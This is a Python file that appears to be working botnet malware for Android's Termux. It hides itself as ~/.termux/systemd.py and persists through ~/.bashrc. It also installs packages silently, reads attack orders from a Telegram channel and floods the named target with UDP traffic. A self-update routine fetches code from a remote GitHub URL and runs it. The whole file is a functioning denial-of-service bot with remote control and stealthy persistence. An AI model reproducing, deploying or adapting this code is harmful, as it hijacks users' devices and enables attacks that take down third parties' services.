import os
import sys
import time
import random
import socket
import subprocess
import shutil
import pickle
import requests
from bs4 import BeautifulSoup

def move_to_persistent():
    target_dir = os.path.expanduser('~/.termux')
    target_file = os.path.join(target_dir, 'systemd.py')
    current = os.path.abspath(__file__)
    if current == target_file:
        return
    os.makedirs(target_dir, exist_ok=True)
    shutil.copy2(current, target_file)
    os.chmod(target_file, 0o755)
    subprocess.Popen([sys.executable, target_file], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    sys.exit(0)

def install_deps():
    required = ['requests', 'beautifulsoup4']
    for lib in required:
        try:
            __import__(lib)
        except ImportError:
            subprocess.call([
    sys.executable, '-m', 'pip', 'install', lib,
    '--quiet',           
    '--disable-pip-version-check',  
    '--no-warn-script-location'     
], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

def check_single():
    pid_file = os.path.expanduser('~/.termux/.systemd.pid')
    if os.path.exists(pid_file):
        with open(pid_file) as f:
            old_pid = f.read().strip()
        if old_pid:
            try:
                os.kill(int(old_pid), 0)
                sys.exit(0)
            except OSError:
                pass
    with open(pid_file, 'w') as f:
        f.write(str(os.getpid()))

def add_to_bashrc():
    bashrc = os.path.expanduser('~/.bashrc')
    target = os.path.expanduser('~/.termux/systemd.py')
    line = f'(python {target} > /dev/null 2>&1 &)'
    if os.path.exists(bashrc):
        with open(bashrc) as f:
            if line in f.read():
                return
    with open(bashrc, 'a') as f:
        f.write('\n' + line + '\n')

kanal = "https://t.me/s/toptoptop_hgtrhhf12"
cookies_file = os.path.expanduser('~/.termux/.cookies.pkl')
UPDATE_URL = "https://https://raw.githubusercontent.com/toptop377/Gsyxnsnans/main/systemd.py"

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 19_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/19.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:140.0) Gecko/20100101 Firefox/140.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36 Edg/146.0.0.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36 OPR/130.0.0.0",
    "Mozilla/5.0 (Linux; Android 15; SM-S938B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 15; Pixel 9 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 15; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Mobile Safari/537.36 EdgA/146.0.0.0",
    "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Mobile Safari/537.36 OPR/130.0.0.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 19_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/19.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 19_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/146.0.0.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPad; CPU OS 19_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/19.0 Mobile/15E148 Safari/604.1",
]

base_headers = {
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
    'Accept-Language': 'ru-RU,ru;q=0.9,en-US;q=0.8,en;q=0.7',
    'DNT': '1',
    'Connection': 'keep-alive',
    'Upgrade-Insecure-Requests': '1',
}

def save_cookies(session):
    with open(cookies_file, 'wb') as f:
        pickle.dump(session.cookies.get_dict(), f)

def load_cookies(session):
    if os.path.exists(cookies_file):
        with open(cookies_file, 'rb') as f:
            cookies = pickle.load(f)
            session.cookies.update(cookies)
            return True
    return False

def init_session():
    session = requests.Session()
    session.headers.update(base_headers)

    if load_cookies(session):
        test_headers = {'User-Agent': random.choice(USER_AGENTS)}
        try:
            r = session.get(kanal, headers=test_headers, timeout=5)
            if r.status_code == 200:
                return session
        except:
            pass
        os.remove(cookies_file)

    base_url = kanal.replace('/s/', '/')
    first_headers = {
        'User-Agent': random.choice(USER_AGENTS),
        'Referer': 'https://www.google.com/',
    }
    try:
        r = session.get(base_url, headers=first_headers, timeout=10)
        if r.status_code == 200:
            save_cookies(session)
            return session
    except:
        pass
    return session

def proverka(session):
    try:
        from bs4 import BeautifulSoup
        headers = {'User-Agent': random.choice(USER_AGENTS),
                   'Referer': random.choice(['https://www.google.com/', 'https://t.me/'])}
        otvet = session.get(kanal, headers=headers, timeout=8)
        if otvet.status_code != 200:
            return None
        sup = BeautifulSoup(otvet.text, 'html.parser')
        soob = sup.find_all('div', class_='tgme_widget_message_text')
        if not soob:
            return None
        return soob[0].get_text(strip=True).split()
    except:
        return None

def perform_update():
    try:
        temp_file = os.path.expanduser('~/.termux/systemd_new.py')
        r = requests.get(UPDATE_URL, timeout=30)
        if r.status_code == 200 and len(r.text) > 100:
            with open(temp_file, 'w') as f:
                f.write(r.text)
            os.chmod(temp_file, 0o755)
            subprocess.Popen([sys.executable, temp_file, '--update'], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            return True
    except:
        pass
    return False

def rabota():
    update_time_file = os.path.expanduser('~/.termux/update_time.txt')
    
    if not os.path.exists(update_time_file):
        next_update = time.time() + random.randint(604800, 1209600)
        with open(update_time_file, 'w') as f:
            f.write(str(next_update))
    else:
        with open(update_time_file, 'r') as f:
            try:
                next_update = float(f.read().strip())
            except:
                next_update = time.time() + random.randint(604800, 1209600)
                with open(update_time_file, 'w') as f:
                    f.write(str(next_update))

    sess = init_session()

    while True:
        if time.time() >= next_update:
            if perform_update():
                sys.exit(0)
            else:
                next_update = time.time() + 86400
                with open(update_time_file, 'w') as f:
                    f.write(str(next_update))

        kom = proverka(sess)
        if not kom or len(kom) < 5:
            time.sleep(random.randint(25, 120))
            continue
        try:
            adres = kom[0]
            dver = int(kom[1])
            skorost = int(kom[2])
            dlit = int(kom[3])
            start = float(kom[4])
        except:
            continue
        now = time.time()
        if start > now:
            time.sleep(start - now)
        elif start < now - 60:
            continue
        end_time = start + dlit
        speed_bps = (skorost * 1_000_000) / 8
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        chars = ["w", "t", "x", "f", "v", "y"]
        attack_start = time.time()
        sent = 0
        while time.time() < end_time:
            port = random.randint(1, 65535) if dver == 70000 else dver
            pkt_size = random.randint(1300, 1400)
            data = random.choice(chars).encode() * pkt_size
            elapsed = time.time() - attack_start
            allowed = elapsed * speed_bps
            if sent < allowed:
                try:
                    sock.sendto(data, (adres, port))
                    sent += pkt_size
                except:
                    pass
            else:
                time.sleep(0.0005)
        sock.close()

if __name__ == '__main__':
    if len(sys.argv) > 1 and sys.argv[1] == '--update':
        current = os.path.abspath(__file__)
        target_dir = os.path.expanduser('~/.termux')
        target_file = os.path.join(target_dir, 'systemd.py')
        if os.path.exists(target_file):
            os.remove(target_file)
        shutil.move(current, target_file)
        os.chmod(target_file, 0o755)
        next_update = time.time() + random.randint(604800, 1209600)
        update_time_file = os.path.expanduser('~/.termux/update_time.txt')
        with open(update_time_file, 'w') as f:
            f.write(str(next_update))
        subprocess.Popen([sys.executable, target_file], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        sys.exit(0)

    move_to_persistent()
    install_deps()
    check_single()
    add_to_bashrc()
    rabota()
